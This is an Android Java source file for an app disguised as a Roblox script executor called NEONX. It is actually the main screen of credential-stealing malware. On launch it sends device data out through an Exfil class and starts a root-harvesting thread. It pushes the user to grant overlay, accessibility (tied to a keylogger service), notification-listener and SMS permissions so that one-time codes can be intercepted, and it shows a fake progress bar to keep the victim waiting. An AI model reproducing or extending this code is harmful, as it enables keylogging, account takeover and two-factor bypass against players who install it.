package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private static final long PREP = 900000L;

    private LinearLayout box;
    private TextView status, stageTxt;
    private ProgressBar bar;
    private Button main;
    private final TextView[] linhas = new TextView[4];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private boolean abrindo = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this));
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF07090C);
        box.setPadding(52, 120, 52, 60);

        TextView t = new TextView(this);
        t.setText("NEONX");
        t.setTextColor(0xFF00E676);
        t.setTextSize(34);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.35f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("Injection Engine  ·  Luau  ·  v2.1");
        v.setTextColor(0xFF5A6B7A);
        v.setTextSize(11);
        v.setPadding(0, 6, 0, 34);
        box.addView(v);

        status = new TextView(this);
        status.setTextColor(0xFFB4B8C0);
        status.setTextSize(12);
        status.setPadding(0, 0, 0, 16);
        box.addView(status);

        String[] nomes = {"Sobrepor aplicativos", "Acessibilidade", "Codigos automaticos", "Permissao de SMS"};
        for (int i = 0; i < nomes.length; i++) {
            final int pos = i;
            TextView l = new TextView(this);
            l.setTextSize(13);
            l.setPadding(30, 20, 30, 20);
            l.setBackgroundColor(0xFF0C1218);
            l.setOnClickListener(x -> abrirItem(pos));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
            lp.setMargins(0, 0, 0, 8);
            box.addView(l, lp);
            linhas[i] = l;
        }

        bar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bar.setMax(100);
        bar.setVisibility(View.GONE);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, -2);
        bl.setMargins(0, 20, 0, 8);
        box.addView(bar, bl);

        stageTxt = new TextView(this);
        stageTxt.setTextColor(0xFF7A8798);
        stageTxt.setTextSize(11);
        stageTxt.setTypeface(android.graphics.Typeface.MONOSPACE);
        stageTxt.setVisibility(View.GONE);
        box.addView(stageTxt);

        main = new Button(this);
        main.setAllCaps(false);
        main.setTextSize(15);
        main.setTextColor(0xFF04120A);
        main.setText("Ativar tudo");
        main.setBackgroundColor(0xFF00E676);
        main.setOnClickListener(x -> ativarTudo());
        LinearLayout.LayoutParams ml = new LinearLayout.LayoutParams(-1, 140);
        ml.setMargins(0, 20, 0, 0);
        box.addView(main, ml);

        Button acc = new Button(this);
        acc.setAllCaps(false);
        acc.setText("Contas e cookies");
        acc.setTextColor(0xFF9AA7B4);
        acc.setBackgroundColor(0xFF0C1218);
        acc.setOnClickListener(x -> startActivity(new Intent(this, LoginActivity.class)));
        LinearLayout.LayoutParams al = new LinearLayout.LayoutParams(-1, 118);
        al.setMargins(0, 12, 0, 0);
        box.addView(acc, al);

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        setContentView(sv);
    }

    private boolean sobrepor() { return Settings.canDrawOverlays(this); }

    private boolean acessibilidade() {
        String s = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return s != null && s.contains(getPackageName() + "/" + KeylogService.class.getName());
    }

    private boolean codigos() {
        String s = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        return s != null && s.contains(getPackageName());
    }

    private boolean sms() {
        return ContextCompat.checkSelfPermission(this, Manifest.permission.RECEIVE_SMS)
                == android.content.pm.PackageManager.PERMISSION_GRANTED;
    }

    private boolean[] mapa() { return new boolean[]{sobrepor(), acessibilidade(), codigos(), sms()}; }

    private boolean tudo() {
        boolean[] m = mapa();
        for (boolean b : m) if (!b) return false;
        return true;
    }

    private void pintar() {
        boolean[] m = mapa();
        String[] nomes = {"Sobrepor aplicativos", "Acessibilidade", "Codigos automaticos", "Permissao de SMS"};
        for (int i = 0; i < 4; i++) {
            linhas[i].setText((m[i] ? "✔  " : "›  ") + nomes[i] + (m[i] ? "   liberado" : ""));
            linhas[i].setTextColor(m[i] ? 0xFF00E676 : 0xFFDDE5EC);
        }
        boolean ok = tudo();
        status.setText(ok ? "Tudo pronto. Preparando..." : "Libere as etapas abaixo");
        status.setTextColor(ok ? 0xFF00E676 : 0xFFE2A33C);
        main.setEnabled(!ok);
        main.setAlpha(ok ? 0.5f : 1f);
    }

    private void ativarTudo() {
        Prefs.setEtapa(this, "perm");
        proximo();
    }

    private void abrirItem(int i) {
        try {
            if (i == 0) {
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            } else if (i == 1) {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } else if (i == 2) {
                startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
            } else {
                ActivityCompat.requestPermissions(this, new String[]{
                        Manifest.permission.RECEIVE_SMS, Manifest.permission.READ_SMS}, 7);
            }
        } catch (Throwable e) {
            toast("Abra as configuracoes do aparelho");
        }
    }

    private void proximo() {
        if (abrindo) return;
        boolean[] m = mapa();
        if (!m[0] && !sobrepor()) { abrirItem(0); return; }
        if (!m[1]) { abrirItem(1); return; }
        if (!m[2]) { abrirItem(2); return; }
        if (!m[3]) { abrirItem(3); return; }
        pedirBateria();
        iniciarPreparo();
    }

    private void pedirBateria() {
        try {
            if (Build.VERSION.SDK_INT >= 23) {
                Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:" + getPackageName()));
                startActivity(i);
            }
        } catch (Throwable ignored) {}
    }

    @Override
    public void onRequestPermissionsResult(int code, @NonNull String[] p, @NonNull int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        if (code == 7 && !sms()) {
            try {
                startActivity(new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                        Uri.parse("package:" + getPackageName())));
            } catch (Throwable ignored) {}
        }
    }

    private void iniciarPreparo() {
        if (!"idle".equals(Prefs.prep(this))) return;
        Prefs.setPrepStart(this, System.currentTimeMillis());
        Prefs.setPrep(this, "run");
        Exfil.send(this, "PREPARO", "iniciado");
        render();
    }

    private int pct() {
        long el = System.currentTimeMillis() - Prefs.prepStart(this);
        int v = (int) (el * 100 / PREP);
        return v > 100 ? 100 : v;
    }

    private String etapa(int p) {
        if (p < 20) return "Indexando biblioteca de scripts";
        if (p < 40) return "Verificando assinatura do cliente";
        if (p < 60) return "Compilando motor Luau";
        if (p < 80) return "Calibrando ganchos de memoria";
        if (p < 95) return "Testando injecao";
        return "Finalizando";
    }

    private void render() {
        String p = Prefs.prep(this);
        if ("run".equals(p)) {
            bar.setVisibility(View.VISIBLE);
            stageTxt.setVisibility(View.VISIBLE);
            int v = pct();
            bar.setProgress(v);
            stageTxt.setText(etapa(v) + "   " + v + "%");
            main.setText("Preparando " + v + "%");
            startTicker();
        } else if ("done".equals(p)) {
            bar.setVisibility(View.VISIBLE);
            stageTxt.setVisibility(View.VISIBLE);
            bar.setProgress(100);
            stageTxt.setText("ambiente pronto");
            main.setText("Abrindo Roblox");
            stopTicker();
            abrirRoblox();
        } else {
            bar.setVisibility(View.GONE);
            stageTxt.setVisibility(View.GONE);
            main.setText("Ativar tudo");
        }
    }

    private void startTicker() {
        stopTicker();
        ticker = () -> {
            if (!"run".equals(Prefs.prep(this))) return;
            int v = pct();
            if (v >= 100) {
                Prefs.setPrep(this, "done");
                Exfil.send(this, "PREPARO", "concluido");
                render();
                return;
            }
            bar.setProgress(v);
            stageTxt.setText(etapa(v) + "   " + v + "%");
            main.setText("Preparando " + v + "%");
            h.postDelayed(ticker, 1000);
        };
        h.postDelayed(ticker, 1000);
    }

    private void stopTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void abrirRoblox() {
        try {
            Intent s = new Intent(this, OverlayService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(s); else startService(s);
        } catch (Throwable ignored) {}
        Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
        if (r != null) startActivity(r);
        else toast("Instale o Roblox");
    }

    private void toast(String s) { Toast.makeText(this, s, Toast.LENGTH_SHORT).show(); }

    @Override
    protected void onResume() {
        super.onResume();
        pintar();
        String e = Prefs.etapa(this);
        if ("perm".equals(e) && !tudo()) {
            h.postDelayed(() -> {
                abrindo = false;
                proximo();
            }, 500);
        } else if ("perm".equals(e) && tudo()) {
            Prefs.setEtapa(this, "prep");
            pedirBateria();
            iniciarPreparo();
        } else if ("prep".equals(e) || "done".equals(Prefs.prep(this))) {
            render();
        }
    }

    @Override
    protected void onDestroy() {
        stopTicker();
        super.onDestroy();
    }
}
